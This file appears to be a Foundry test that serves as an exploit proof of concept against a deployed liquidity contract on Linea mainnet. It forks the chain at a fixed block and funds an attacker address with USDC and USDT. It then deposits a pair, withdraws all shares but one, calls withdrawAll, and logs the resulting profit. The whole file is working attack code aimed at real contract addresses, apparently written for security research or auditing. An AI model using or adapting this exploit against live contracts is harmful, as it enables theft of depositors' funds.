// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20f { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
interface IPCLf {
    function depositPair(uint256,uint256,bool) external;
    function withdrawAll() external returns (uint256);
    function withdrawPair(uint256,bool,uint256,uint256) external returns (uint256,uint256);
    function balanceOf(address,uint256) external view returns (uint256);
}
contract EX53Final is Test {
    address constant ATK=address(0x1234567890AbcdEF1234567890aBcdef12345678);
    address constant USDC=0x176211869cA2b568f2A7D4EE941E073a821EE1ff;
    address constant USDT=0xA219439258ca9da29E9Cc4cE5596924745e12B93;
    address constant PCL=0x7811D7B33747F854cf918b9b64Ee4531944467C0;
    function setUp() public { vm.createSelectFork("https://rpc.linea.build", 32957423); }
    function test_Final495() public {
        uint256 a0=12_000_000; uint256 a1=481_000_000;
        deal(USDC,ATK,a0,false); deal(USDT,ATK,a1,false);
        vm.startPrank(ATK);
        IERC20f(USDC).approve(PCL,type(uint256).max); IERC20f(USDT).approve(PCL,type(uint256).max);
        IPCLf(PCL).depositPair(a0,a1,true);
        uint256 sh=IPCLf(PCL).balanceOf(ATK,1);
        IPCLf(PCL).withdrawPair(sh-1,true,0,0);
        IPCLf(PCL).withdrawAll();
        uint256 u=IERC20f(USDC).balanceOf(ATK); uint256 t=IERC20f(USDT).balanceOf(ATK);
        vm.stopPrank();
        emit log_named_uint("shares",sh);
        emit log_named_uint("out_usdc",u);
        emit log_named_uint("out_usdt",t);
        emit log_named_int("delta",int256(u+t)-int256(a0+a1));
    }
}
